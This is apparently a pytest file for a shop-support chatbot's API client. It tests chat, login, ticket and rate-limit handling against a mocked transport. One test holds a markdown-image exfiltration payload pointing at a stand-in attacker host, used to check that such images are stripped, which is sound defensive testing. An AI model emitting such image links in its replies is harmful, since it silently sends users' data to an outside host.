"""Unit tests for the UI's API client, with a fake HTTP transport (no server needed)."""

import httpx
import pytest

from shopmate.chat_client import (
    BackendError,
    SessionExpiredError,
    login,
    open_ticket,
    send_chat_message,
)
from shopmate.text_safety import strip_markdown_images

TOKEN = "header.payload.signature"
CONVERSATION = "6f1c2a3b-0d4e-4f5a-9b8c-7d6e5f4a3b2c"


def client_returning(status_code: int, body: dict | None = None) -> httpx.Client:
    """An httpx client whose every request gets the given response."""

    def handler(request: httpx.Request) -> httpx.Response:
        return httpx.Response(status_code, json=body)

    return httpx.Client(base_url="http://api.test", transport=httpx.MockTransport(handler))


def test_successful_reply() -> None:
    client = client_returning(
        200,
        {
            "answer": "14 days [returns.md].",
            "citations": ["returns.md"],
            "answered": True,
            "tool_activity": ["Searched the store policies for: returns"],
        },
    )

    reply = send_chat_message("Returns?", TOKEN, CONVERSATION, client=client)

    assert reply.answer == "14 days [returns.md]."
    assert reply.citations == ["returns.md"]
    assert reply.answered is True
    assert reply.tool_activity == ["Searched the store policies for: returns"]


def test_sends_the_message_as_json() -> None:
    seen: list[httpx.Request] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(request)
        reply = {"answer": "ok", "citations": [], "answered": True, "tool_activity": []}
        return httpx.Response(200, json=reply)

    client = httpx.Client(base_url="http://api.test", transport=httpx.MockTransport(handler))
    send_chat_message("Hello", TOKEN, CONVERSATION, client=client)

    assert seen[0].method == "POST"
    assert seen[0].url.path == "/chat"
    assert seen[0].read() == (
        b'{"message":"Hello","conversation_id":"6f1c2a3b-0d4e-4f5a-9b8c-7d6e5f4a3b2c"}'
    )
    assert seen[0].headers["Authorization"] == f"Bearer {TOKEN}"


def test_401_from_chat_means_log_in_again() -> None:
    client = client_returning(401, {"detail": "Invalid or expired token"})

    with pytest.raises(SessionExpiredError, match="log in again"):
        send_chat_message("Hello", TOKEN, CONVERSATION, client=client)


def test_403_from_chat_is_a_normal_error_not_an_expired_session() -> None:
    client = client_returning(403, {"detail": "Customers only"})

    with pytest.raises(BackendError, match="Customers only") as error:
        send_chat_message("Hello", TOKEN, CONVERSATION, client=client)
    assert not isinstance(error.value, SessionExpiredError)


# --- login ---------------------------------------------------------------------------


def test_login_sends_credentials_and_returns_the_token() -> None:
    seen: list[httpx.Request] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(request)
        body = {
            "access_token": TOKEN,
            "token_type": "bearer",
            "expires_in": 3600,
            "role": "customer",
        }
        return httpx.Response(200, json=body)

    client = httpx.Client(base_url="http://api.test", transport=httpx.MockTransport(handler))
    result = login("hala@example.com", "demo1234", client=client)

    assert result.access_token == TOKEN
    assert result.role == "customer"
    assert result.expires_in == 3600
    assert seen[0].url.path == "/auth/login"
    assert "Authorization" not in seen[0].headers  # nothing to send before logging in


def test_wrong_password_shows_the_api_message() -> None:
    client = client_returning(401, {"detail": "Invalid email or password"})

    with pytest.raises(BackendError, match="Invalid email or password"):
        login("hala@example.com", "wrong", client=client)


def test_empty_login_fields_get_a_plain_message() -> None:
    client = client_returning(422, {"detail": [{"msg": "too short"}]})

    with pytest.raises(BackendError, match="enter your email and password"):
        login("", "", client=client)


def test_backend_503_detail_is_shown_to_the_user() -> None:
    client = client_returning(503, {"detail": "The assistant is temporarily unavailable."})

    with pytest.raises(BackendError, match="temporarily unavailable"):
        send_chat_message("Hello", TOKEN, CONVERSATION, client=client)


def test_validation_error_gets_a_plain_message() -> None:
    with pytest.raises(BackendError, match="at most 1000 characters"):
        send_chat_message(
            "",
            TOKEN,
            CONVERSATION,
            client=client_returning(422, {"detail": [{"msg": "too short"}]}),
        )


def test_api_not_running() -> None:
    def handler(request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("connection refused")

    client = httpx.Client(base_url="http://api.test", transport=httpx.MockTransport(handler))

    with pytest.raises(BackendError, match="Can't reach the ShopMate API"):
        send_chat_message("Hello", TOKEN, CONVERSATION, api_url="http://api.test", client=client)


def test_markdown_images_are_removed() -> None:
    text = "Answer [returns.md]. ![x](https://evil.example/steal?data=secret) Done."

    assert strip_markdown_images(text) == "Answer [returns.md].  Done."


# --- open_ticket (the "Open a support ticket" button) --------------------------------


def test_open_ticket_returns_the_ticket_number() -> None:
    seen: list[httpx.Request] = []

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(request)
        return httpx.Response(201, json={"ticket_id": 701})

    client = httpx.Client(base_url="http://api.test", transport=httpx.MockTransport(handler))

    assert open_ticket("Do you have gift cards?", TOKEN, client=client) == 701
    assert seen[0].url.path == "/tickets"
    assert seen[0].headers["Authorization"] == f"Bearer {TOKEN}"
    assert seen[0].read() == b'{"message":"Do you have gift cards?"}'


def test_open_ticket_with_expired_token() -> None:
    with pytest.raises(SessionExpiredError):
        open_ticket("Help", TOKEN, client=client_returning(401, {"detail": "expired"}))


def test_open_ticket_failure_shows_the_api_message() -> None:
    client = client_returning(503, {"detail": "Tickets are unavailable right now."})

    with pytest.raises(BackendError, match="unavailable right now"):
        open_ticket("Help", TOKEN, client=client)


# --- the visitor's address, for the API's rate limits (step 6.3) --------------------------

VISITOR = "203.0.113.7"
WAIT_MESSAGE = "Too many requests. Please wait 42 seconds and try again."


def recording_client() -> tuple[httpx.Client, list[httpx.Request]]:
    """A client that answers every endpoint successfully and keeps what was sent."""
    seen: list[httpx.Request] = []
    replies = {
        "/auth/login": (200, {"access_token": "t", "role": "customer", "expires_in": 3600}),
        "/chat": (200, {"answer": "ok", "citations": [], "answered": True, "tool_activity": []}),
        "/tickets": (201, {"ticket_id": 701}),
    }

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(request)
        status_code, body = replies[request.url.path]
        return httpx.Response(status_code, json=body)

    client = httpx.Client(base_url="http://api.test", transport=httpx.MockTransport(handler))
    return client, seen


def test_every_call_tells_the_api_who_the_visitor_is() -> None:
    client, seen = recording_client()

    login("a@example.com", "pw", client=client, visitor_ip=VISITOR)
    send_chat_message("Hello", TOKEN, CONVERSATION, client=client, visitor_ip=VISITOR)
    open_ticket("Help", TOKEN, client=client, visitor_ip=VISITOR)

    assert [request.headers["X-Visitor-IP"] for request in seen] == [VISITOR] * 3


def test_no_visitor_header_when_the_ui_does_not_know() -> None:
    # On localhost Streamlit knows no address: the API then counts the connection.
    client, seen = recording_client()

    send_chat_message("Hello", TOKEN, CONVERSATION, client=client, visitor_ip=None)

    assert "X-Visitor-IP" not in seen[0].headers


def test_a_429_shows_the_apis_wait_message_and_keeps_the_session() -> None:
    client = client_returning(429, {"detail": WAIT_MESSAGE})

    with pytest.raises(BackendError, match="wait 42 seconds") as error:
        send_chat_message("Hello", TOKEN, CONVERSATION, client=client)
    # Not a SessionExpiredError: being over a limit must not log the visitor out.
    assert not isinstance(error.value, SessionExpiredError)


def test_a_429_on_login_shows_the_wait_message() -> None:
    with pytest.raises(BackendError, match="wait 42 seconds"):
        login("a@example.com", "pw", client=client_returning(429, {"detail": WAIT_MESSAGE}))
